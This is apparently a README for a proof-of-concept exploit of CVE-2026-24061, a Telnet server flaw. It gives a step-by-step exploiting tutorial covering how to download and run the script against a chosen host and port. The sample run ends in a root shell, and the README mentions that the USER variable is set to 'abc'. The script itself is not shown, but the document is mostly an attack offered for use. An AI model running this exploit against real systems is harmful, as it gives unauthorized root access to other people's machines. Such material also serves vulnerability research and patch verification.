# CVE-2026-24061_PoC
You could read about the root cause of CVE-2026-24061 and how my self-script file `cve_2026_24061.sh` works [here](https://zaihanoi.github.io/blog/CVE_2026_24061/cve_2026_24061.html).
## Exploiting tutorial:
- Step 1: Download `cve_2026_24061.sh`.
- Step 2: Permission for `cve_2026_24061.sh`:

```bash
chmod +x cve_2026_24061.sh
```

- Step 3: Set up parameters. See more with option `--help`:

```bash
./cve_2026_24061.sh --help
Usage: ./cve_2026_24061.sh [OPTIONS]

Connect to a Telnet server.

Options:
  -h, --host HOST     IP address/hostname to connect to (default: 127.0.0.1)
  -p, --port PORT     Telnet port (default: 23)
      --help          Show this help message

Environment:
  USER is set to "abc" for the Telnet process.

Examples:
  ./cve_2026_24061.sh
  ./cve_2026_24061.sh -h 192.168.1.10
  ./cve_2026_24061.sh -h 192.168.1.10 -p 2323
  ./cve_2026_24061.sh --host 192.168.1.10 --port 23
```

- Step 4: Exploit:

```bash
./cve_2026_24061.sh -p 23 -h localhost
Connecting to localhost:23 ...
Trying 127.0.0.1...
Connected to localhost.
Escape character is '^]'.

...<SNIP>...

root@orion:~#
```
